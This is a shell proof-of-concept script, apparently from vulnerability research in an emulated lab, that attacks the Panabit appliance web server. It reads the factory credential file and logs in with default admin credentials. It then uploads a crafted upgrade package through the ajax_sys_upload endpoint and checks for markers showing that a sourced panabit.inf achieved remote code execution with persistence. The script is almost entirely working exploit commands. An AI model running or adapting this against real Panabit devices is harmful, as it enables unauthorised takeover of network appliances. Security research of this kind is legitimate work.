# B08-25 PoC C - runs INSIDE the emulated Panabit guest (lab command channel) and talks to the
# vendor web server ipe_httpd over HTTPS like a remote browser would (same vendor page flow:
# login -> upload -> confirm; see admin/html/system/sys_upgrade_center.html).
# The package arrives base64-encoded in the heredoc below (make_web_cmd.py fills it in).
. /etc/PG.conf
B=https://192.168.0.200
CURL=/usr/bin/curl
echo "[web server]"; netstat -lnt 2>/dev/null | grep ':443'
echo "[factory default credential file /usr/ramdisk/admin/.htpasswd]"; cat /usr/ramdisk/admin/.htpasswd
cat > /tmp/poc_syspkt.b64 <<'__B64_PKG__'          # the guest has no base64(1); openssl decodes it below
__B64__
__B64_PKG__
openssl base64 -d -in /tmp/poc_syspkt.b64 -out /tmp/poc_syspkt.tgz
echo "[package]"; ls -la /tmp/poc_syspkt.tgz; md5sum /tmp/poc_syspkt.tgz
tar -tzf /tmp/poc_syspkt.tgz | grep -E 'poc/(urlencode|\.htpasswd|etc/panabit\.inf|bin/panaos)$'
rm -f /tmp/poc_upload_inf_rce.txt

echo "=== C1 login: POST /login/user.cgi?action=local_login  (admin / panabit, factory default) ==="
rm -f /tmp/cj
${CURL} -k -s -m 30 -c /tmp/cj -D /tmp/poc_login.h "$B/login/user.cgi?action=local_login&palang=ch&verify_code=&username=590b62dd4a42161f3bcfa16e2baf6b33&password=ee5c4080bbe094ffb47a84b32b8cabd8"; echo
grep -i -E '^(HTTP|Set-Cookie)' /tmp/poc_login.h

echo "=== C2 upload: POST /cgi-bin/system/ajax_sys_upload?action=upload_syspkt  (multipart, file=poc_syspkt.tgz) ==="
${CURL} -k -s -m 180 -b /tmp/cj -F "file=@/tmp/poc_syspkt.tgz;type=application/x-compressed-tar" "$B/cgi-bin/system/ajax_sys_upload?action=upload_syspkt" -D /tmp/poc_upload.h; echo
grep -i -E '^(HTTP|Content-Type)' /tmp/poc_upload.h
echo "[marker written by the sourced etc/panabit.inf (ajax_sys_upload:190)]"; cat /tmp/poc_upload_inf_rce.txt 2>&1
cat /usr/panabit/poc_upload_inf_rce_persistent.txt 2>&1
echo "[staged package /usr/ramdisk/sysupgrade]"; ls /usr/ramdisk/sysupgrade/ 2>&1; ls -la /usr/ramdisk/sysupgrade/*/bin/panaos* /usr/ramdisk/sysupgrade/*/etc/panabit.inf 2>&1
echo "[bin/panaos on disk before confirm]"; ls -la /usr/panabit/bin/panaos /usr/ramdisk/bin/panaos; md5sum /usr/panabit/bin/panaos
